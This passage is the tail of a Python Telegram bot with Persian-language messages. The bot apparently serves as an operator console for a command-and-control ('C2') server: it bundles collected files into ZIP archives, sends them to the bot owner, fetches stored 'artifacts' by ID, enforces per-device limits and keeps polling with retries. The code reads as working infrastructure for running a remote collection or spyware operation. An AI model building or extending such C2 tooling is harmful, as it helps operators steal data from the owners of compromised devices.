    if not archives:
        await callback.message.answer("📦 چیز جدیدی برای بسته‌بندی نیست.")
        return
    total = sum(int(a.get("bundled_files") or 0) for a in archives)
    await callback.message.answer(
        f"📦 {len(archives)} فایل ZIP ساخته شد ({total} فایل).\n"
        "برای مالک ربات در تلگرام فرستاده شد و در /files ثبت است."
    )


@dp.callback_query(F.data.startswith("file:"))
async def on_file(callback: CallbackQuery, c2: C2Client) -> None:
    artifact_id = int((callback.data or "").split(":", 1)[1])
    await callback.answer("در حال دانلود…")
    if callback.message is not None:
        await send_artifact(callback.message, c2, artifact_id)


@dp.message(Command("get"))
async def on_get(message: Message, command: CommandObject, c2: C2Client) -> None:
    raw = (command.args or "").strip()
    if not raw.isdigit():
        await message.answer("استفاده: <code>/get &lt;artifact_id&gt;</code>")
        return
    await send_artifact(message, c2, int(raw))


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------


class BotConfigError(RuntimeError):
    """A required setting is missing; retrying cannot help."""


def make_bot() -> Bot:
    session = AiohttpSession(proxy=TELEGRAM_PROXY or None, timeout=20)
    return Bot(
        BOT_TOKEN,
        session=session,
        default=DefaultBotProperties(parse_mode=ParseMode.HTML),
    )


async def _run_once(base_url: str, api_token: str) -> None:
    global _active_bot

    bot = make_bot()
    _active_bot = bot
    c2 = C2Client(base_url, api_token)
    dp["c2"] = c2
    dp["operator_token"] = api_token
    try:
        me = await bot.get_me()
        # Prove the operator token before polling: a misconfigured second
        # instance must fail here instead of stealing Telegram updates and
        # then erroring on every button.
        await c2.stats()
        log.info(
            "connected as @%s (id=%s) · c2=%s · allowed=%s",
            me.username,
            me.id,
            base_url,
            sorted(ALLOWED_IDS),
        )
        await bot.delete_webhook(drop_pending_updates=True)
        # The web service runs this task in its own event loop, so it must not
        # install signal handlers or close a session it does not own.
        await dp.start_polling(bot, handle_signals=False, close_bot_session=False)
    finally:
        _active_bot = None
        await c2.close()
        await bot.session.close()
        log.info("telegram bot stopped")


async def serve(
    base_url: str | None = None,
    token: str | None = None,
    retry: bool = True,
) -> None:
    """Poll Telegram until cancelled.

    Called by ``python bot.py`` and by the web service, which runs it as a
    background task so one Railway deploy carries both the API and the bot.
    """
    if not BOT_TOKEN:
        raise BotConfigError(
            "TELEGRAM_BOT_TOKEN تنظیم نشده — .env را از .env.example بساز."
        )

    store.init_db()
    ALLOWED_IDS.update(_load_saved_ids())
    load_device_limits()

    if not ALLOWED_IDS:
        raise BotConfigError(
            "TELEGRAM_ALLOWED_IDS خالی است. آیدی عددی خودت را از @userinfobot "
            "بگیر و در .env بگذار؛ وگرنه ربات به هیچ‌کس جواب نمی‌دهد."
        )

    target = base_url or C2_URL
    api_token = token if token is not None else API_TOKEN
    delay = 5
    while True:
        try:
            await _run_once(target, api_token)
            return
        except asyncio.CancelledError:
            raise
        except Exception as exc:  # noqa: BLE001 - keep the bot alive
            if not retry:
                raise
            log.warning(
                "telegram bot stopped (%s: %s); retrying in %d s",
                exc.__class__.__name__,
                exc,
                delay,
            )
            await asyncio.sleep(delay)
            delay = min(delay * 2, 300)


async def main() -> None:
    await serve()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except BotConfigError as exc:
        raise SystemExit(str(exc)) from exc
    except KeyboardInterrupt:
        pass
